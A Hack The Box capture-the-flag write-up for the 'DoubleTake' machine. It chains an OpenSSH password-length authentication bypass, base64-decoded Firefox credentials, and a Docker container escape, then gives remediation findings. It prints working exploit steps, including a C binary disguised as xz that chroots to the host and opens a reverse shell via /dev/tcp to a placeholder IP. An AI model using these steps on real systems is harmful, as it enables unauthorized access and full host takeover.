---
title: 'WriteUp: DoubleTake | HTB'
date: 2026-12-01
lastmod: 2026-12-05
draft: false
tags:
- Linux
- Web
- SSH
- Docker
- CVE-2026-123158
- CVE-2026-41567
- xz
- Authentication-Bypass
- Container-Escape
categories:
- WriteUps
author: MaxisFront
description: 'HTB DoubleTake Machine | Challenge made by: TheCyberGeek'
image: DoubleTake_Shield.png
hideReadingTime: false
---
> All rights reserved by **Hack The Box LTD**.

{{< alert info >}}

> Summary

- Exploitation of `10.6` of `OpenSSH` (`CVE-2026-123158`).
- Exploitation of unsecured `web`-based credentials.
- `Binary Replacing` attack against the `xz` command.
- `Container Escape` via `docker` (`CVE-2026-41567`)
- Security recommendations to prevent and mitigate vulnerabilities on this machine.

{{< /alert>}}

#### Skills Used

- Port and service enumeration.
- Use of basic GNU/Linux-based commands.
- Exploiting an `Authentication Bypass` via `SSH`.
- Locating `Unsecured credentials` and decoding them using `base64`.
- Creating a `reverse shell` written in `C`.
- Replacing the victim machine’s `XZ` binary to gain `RCE`.

#### Tools Used

- ping
- Nmap
- ssh
- python3
- gcc
- tar
- nc

------------------------------------------------------------------------

## Vulnerability Assesment and Analysis

The `HTB` platform provides us with the target `IP` address `10.129.192.159`, which can be reached by connecting through the `VPN` assigned to us by the platform.

We check whether it is possible to establish a connection between the victim machine and ours:

![Recorrido de traza ICMP a máquina víctima](images/1_DoubleTake-ping-traceroute.png)

The ICMP trace route is successful. Thus, the TTL value is `63`, indicating a ***potential*** `Linux/Unix`-based `OS` since it is close to 64.

### Port Scanning

We performed a scan of the system’s 65,535 `TCP` ports using the `Nmap` tool, focusing on those with an open status:

``` bash
nmap -p- --open --min-rate 5000 -Pn -n -oN nmap-scan 10.129.192.159
```

![Enumeración de los 65535 puertos de la máquina victima](images/2_DoubleTake-nmap-scan.png)

> <= Important => In enterprise environments, sending large numbers of `TCP`, `ICMP`, or `UDP` packets often causes network congestion, potentially triggering an accidental `DoS` attack or causing the traffic to be blocked by monitoring systems.

### Port Enumeration

We observed that ports 22 `(SSH)` and 80 `(HTTP)` are active. From this point on, we can enumerate the services using `Nmap`.

``` bash
nmap -p22,80 -sCV -oN ports-enum 10.129.192.159
```

![Enumeración de servicios y versiones de puertos](images/3_DoubleTake-ports-enumeration.png)

After analyzing the port scan results, we can summarize them in the following table:

| Port | Service |           Version           |                                                                                            Notes                                                                                            |
| :--: | :-----: | :--------------------------: | :-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------: |
|  22  |   ssh   | OpenSSH 10.6 (protocol 2.0) |  > SSH version released on *October 6, 2026*. This version is potentially affected by the `CVE-2026-123158` vulnerability, which allows access without knowing a valid user's password.  |
|  80  |  http   |    nginx 1.24.0 (Ubuntu)    | > `NGINX` version released on *April 11, 2023*. It exposes an authentication panel when attempting to access the `web` application's resources (identifiable due to the `http-auth` feature). |

> Tools such as `whatweb` (command-line tool) or `Wappalyzer` (browser extension) are very useful when we want to identify only the technologies used by an HTTP service.

Based on the table, we can identify potential attack vectors against the target:

> - Port 22 (`SSH`): `OpenSSH 10.6` service affected by the `CVE-2026-123158` vulnerability, also known as `SSHole`, allowing access to a server without a valid password for certain accounts. Common in distributions compiled with the `musl libc` library without `PAM` support (lightweight or container-based, such as `Alpine` or `OpenWRT`).
>
> - Port 80 (`HTTP`): Web application hosted via an outdated `nginx 1.24.0` service. Although the service on port `22` indicates the use of a lightweight distro, the `HTTP` service suggests the possible presence of an `Ubuntu` distribution: possible use of containers via `Docker` or other virtualization technology

### Enumeration of the HTTP service

Before accessing the target’s `DoubleTake` website, a temporary IP `mapping` from the target IP to the website is set up. This is done by modifying the `/etc/hosts` file:

``` bash
sudoedit /etc/hosts
```

![Integrar IP de máquina víctima a hosts conocidos](images/4_DoubleTake-map-ip-into-etc-hosts.png)

Although the `DoubleTake` IP address has been added to the list of known `hosts`, it is suspected that access will be restricted due to the presence of the `http-auth` feature.

![Panel de autenticación de la aplicación web](images/5_DoubleTake-web-application-auth-pannel.png)

Due to the lack of credentials, analysis of this service will be put on hold until valid credentials are located.

### Enumeration of the SSH Service

During the enumeration phase using `nmap`, the service behind the `HTTP` protocol indicates at first glance that the `Host`’s operating system is based on the `Ubuntu` distribution. Despite this, the version of the `OpenSSH` service is `10.6`, with no distinctive metadata such as `Ubuntu 3ubuntu0.13`.

To verify that no additional information has been omitted, we check using ``ssh`` in `verbose` mode:

``` bash
ssh -v doubletake.htb
```

![Enumeración de la versión de SSH en la máquina víctima](images/6_DoubleTake-ssh-banner-grabbing.png)

Due to the lack of metadata, we may be dealing with a minimalist `Linux`-based distribution, potentially running inside a container (due to the discrepancy between the `HTTP` and `SSH` protocol banners).

|                                                                                        `Authentication Bypass`                                                                                        |
|:-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------:|
| The presence of `OpenSSH 10.6`, which is potentially affected by the CVE-2026-123158 vulnerability, allows login as a user without a password when the password field in `/etc/shadow` contains a `*` |

## Exploitation

From this point on, we focus on attempting to gain access to the `DoubleTake` system using various methods.

### SSH: CVE-2026-123158

The `CVE-2026-123158` vulnerability, classified as an `Authentication Bypass`, allows us to authenticate via the `SSH` service as an existing user without knowing their password.

The vulnerability depends on several configurations:

1.  `OpenSSH` version prior to `10.6p2`.
2.  A distribution compiled with the `musl libc` library without the `PAM` authentication system (`Alpine` maintains this configuration by default).
3.  The target user must not have password-based login (`*` symbol in the `/etc/shadow` file), nor a second account that requires it.
4.  The `SSH` server must have the ``PasswordAuthentication yes`` option enabled.

The entered password must be longer than `257 bytes` and shorter than `1025 bytes`. This is because `crypt()` allows strings no longer than `256 bytes`, returning `*` if the condition is violated (*the same value applies to accounts without a password*). On the other hand, `sshd` only allows keys up to `1024 bytes` in length and will reject them if they are longer.

Finally, it’s worth noting that in `cloud` infrastructures, `Alpine` is one of the most widely used distributions because it’s extremely lightweight. Consequently, all cloud images of this distribution come with the `alpine` user created by default without a default password. This presents a potential user for the `SSH` service.

We generate a password within the allowed range. A useful tool for this is `Python`:

``` bash
python3 -c 'print("m"*257)'
```

We copy the `output` of the command and attempt to log in via `SSH` as the `alpine` user:

``` bash
ssh alpine@doubletake.htb # Password >= 257 bytes && <= 1024 bytes
```

![Estableciendo conexión como el usuario alpine por SSH](images/7_DoubleTake-ssh-connection.png.png)

After gaining remote access to the victim machine, we proceed to enumerate the internal files in search of privileged data.

Inside the directory ``/home/alpine/.mozilla/firefox/zentara.default``, we identify a file of interest: ``logins.json``. We proceed to read its contents.

``` bash
cat /home/alpine/.mozilla/firefox/zentara.default/logins.json
```

This file stores the logins made in the `firefox` browser. We locate potential credentials:

``` json
"encryptedUsername":"Ym9i",
"encryptedPassword":"Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==",
"encType":0
```

> Based on the value of the ``encType`` parameter, we determine that the encryption type used is `base64`.

We proceed to decode the `strings` using the `base64` tool:

``` bash
echo "Ym9i" | base64 -d
echo "Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==" | base64 -d
```

![Decodificado de las credenciales del usuario bob](images/8_DoubleTake-bob-credentials-decoding.png)

> The identified user is `bob`, with the password `CorrectHorseBatteryStaple`.

### Web (Zentara)

Since the `web` enumeration phase was postponed, we attempted to use the newly obtained credentials to gain access (`bob`:`CorrectHorseBatteryStaple`).

![Inicio de la aplicación web de agentes de IA y desarrollo](images/9_DoubleTake-Zentara-web-application.png)

We identified that it is a web application with different layers: a chat feature with AI agents, as well as sections for status, configuration, and internal file management.

Within the URL `http://doubletake.htb/status`, we identified services running locally on the server, as well as their respective versions.

![Enumeración de la versión local de docker](images/10_DoubleTake-bob-identifying-the-docker-version-used.png)

We observed that the `docker` virtualization technology is running version `29.5.0`, which is affected by the `CVE-2026-41567` vulnerability.

### Docker: CVE-2026-41567

The `CVE-2026-41567` vulnerability occurs when the host system uploads or copies `.tar` files (compressed with `xz` or `gzip`) to a container, causing the `host` system to use the guest system’s file system, thereby allowing an attacker to replace a legitimate binary with a malicious one (whether `xz` or `gzip`).

Exploiting this vulnerability is a clear path to `RCE` (`Remote Code Execution`). To do this, the `xz` binary—which is located in `/usr/bin/xz` on most systems—is manipulated.

On our attacker machine, we can create a `script` capable of modifying the root and working directory paths, thereby gaining access to the `host` machine and establishing a `reverse shell` in the process.

``` c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>

int main(int argc, char *argv[]) {

  mount("proc", "/proc", "proc", 0, NULL); // Mount the proc fylesystem at /protc
  chroot("/proc/1/root"); // Change the root container to the host one
  chdir("/"); // Change the current work directory to the new root path
  execl("/bin/bash", "bash", "-c", "bash -i >& /dev/tcp/IP/PORT 0>&1", NULL);
  
  return 1;
}
```

After saving the file with a `.c` extension, the code is compiled using `gcc` with the name of the target binary, which is `xz`:

``` bash
gcc -static -o xz filename.c
```

> - `static`: This includes the libraries from our machine. Useful for avoiding variations between systems.

Next, the binary is packaged into a `.tar` file so it can be uploaded via the web application. This can be done using the `tar` tool.

``` bash
tar -cf rv_binary.tar xz
```

> `-cf (create, file)`: Specifies the creation of a `.tar` file and sets the name of the resulting file (in this case, `rv_binary.tar`).

We navigate to the URL `http://doubletake.htb/deploy` to upload the packaged file to the container, specifying path `/usr/bin` as the `path`—the remote location of the `xz` binary that we want to replace with our malicious program.

![Subida del script malicioso](images/11_DoubleTake-uploading-malicious-script.png)

To execute the program, we must upload a compressed file that acts as a `trigger`, so that the system calls the container’s `xz` binary. To do this, we create a dummy file, package it with `tar`, and compress it using the `xz` algorithm

``` bash
touch dummyfile
tar -cJf trigger.tar.xz dummyfile
```

> `-J`: Specifies the use of the `xz` compression algorithm.

As a final step, we set our attacker machine to listen mode using `nc` on any port:

``` bash
nc -lvnp 4444
```

Finally, we upload the ``trigger.tar.xz`` file.

![Subida del archivo trigger con extensión .tar.xz](images/12_DoubleTake-uploading-trigger-file.png)

In our terminal, we verify that the process was successful:

![Escalada de privilegios como usuario root](images/13_DoubleTake-scalating-to-root-user.png)

We now have a `bash` session as the `root` user, giving us full control of the `DoubleTake` system.

## Impact

An attacker with the permissions of a regular user, such as `alpine` or `bob`, is capable of:

> - Read files within the compromised user’s `home` directory, accessing local resources of applications such as `firefox`.
> - Access to credentials stored in the unencrypted ``logins.json`` file—which are usable in production and can be reused on the web service exposed on port `80`.
> - Interact with `Zentara` application tools (agent-based chat, service status, and file deployment with the ability to overwrite files on the guest system).
> - Ability to perform a `Container Escape` by exploiting the web service and local tools.

An attacker with `root` privileges on the guest system gains the following capabilities:

> - Evade the container isolation system, gaining full control of the host system.
> - Ability to access other guest systems within the host (lateral movement).
> - Installing persistent malicious software (such as `backdoors` and scheduled tasks) capable of surviving a reboot or the deletion of containers.

# Summary

The `DoubleTake` machine exhibited a chain of vulnerabilities that, when exploited, allow for full control of the host system: `Authentication Bypass` via `OpenSSH`, use of insecurely stored credentials for a `Firefox` profile, and finally, executing a `Container Escape` through a vulnerability in the `daemon` for the `Docker` service.

The following section details the findings, their severity, and guidelines for preventing this type of failure.

### Findings

> `Authentication Bypass` in the `OpenSSH` service

| ID  |                    **Vulnerability**                     |         **Severity**          |                                                                                                    Description                                                                                                    |
|:---:|:--------------------------------------------------------:|:-----------------------------:|:-----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------:|
| MF1 | CWE-287: Insufficient Authentication (`CVE-2026-123158`) | {{< exptag "alta">}} 8.1 {{</exptag >}} | `OpenSSH` version `10.6p1` on distributions compiled with `musl libc` without `PAM`, allowing authentication as a user without a password (use of `*` in `/etc/shadow`) with a key between `257` and `1024 bytes` |

{{< alert error >}}

Immediate Actions

> - Update `OpenSSH 10.6p1` to `OpenSSH 10.6p2` to fix the `CVE-2026-123158` vulnerability.
> - Disable the ``PasswordAuthentication`` option on accounts where it is not critical, opting instead for `SSH` keys.
> - Lock or delete accounts without a configured password that have been continuously inactive.

{{< /alert>}}

> Insecure storage of credentials

| ID  |                 **Vulnerability**                  |          **Severity**          |                                                                        Description                                                                         |
|:---:|:--------------------------------------------------:|:------------------------------:|:----------------------------------------------------------------------------------------------------------------------------------------------------------:|
| MF2 | CWE-257: Storing passwords in a recoverable format | {{< exptag "alta">}} High {{</exptag >}} | `web` credentials for user `bob` stored for user `Alpine`’s `Firefox` profile, encoded in `base64` without using the browser’s `default` secure encryption |

{{< alert error >}}

Immediate Measures

> - Use secure encryption, such as `profiles.json`, for sensitive files like `AES-256-CBC`, and implement the use of a master key via the `key4.db` file for `firefox`.
> - Restrict access and read permissions between system accounts for the `/home` directories.
> - Periodically rotate credentials that grant access to internal services.

{{< /alert>}}

> `Container Escape` via binary resolution in `Docker`

| ID  |                 **Vulnerability**                  |          **Severity**           |                                                                                                          Description                                                                                                           |
|:---:|:--------------------------------------------------:|:-------------------------------:|:------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------:|
| MF3 | CWE-427: Unescaped path element (`CVE-2026-41567`) | {{< exptag "alta">}} 7.2 {{</exptag >}} | `Docker Engine 29.5.0` resolves decompression binaries (`xz` and `gzip`) from the container’s file system instead of the `host` system, allowing for `binary hijacking` and leading to `RCE` as the host system’s `root` user. |

{{< alert error >}}

Immediate Actions

> - Update `Docker Engine` to version `29.5.1` or later to fix the `CVE-2026-41567` vulnerability.
> - Restrict the upload of compressed files to specific production paths.
> - Restrict access to the web application from untrusted sources; implement `2FA` verification and login history tracking.

{{< /alert>}}
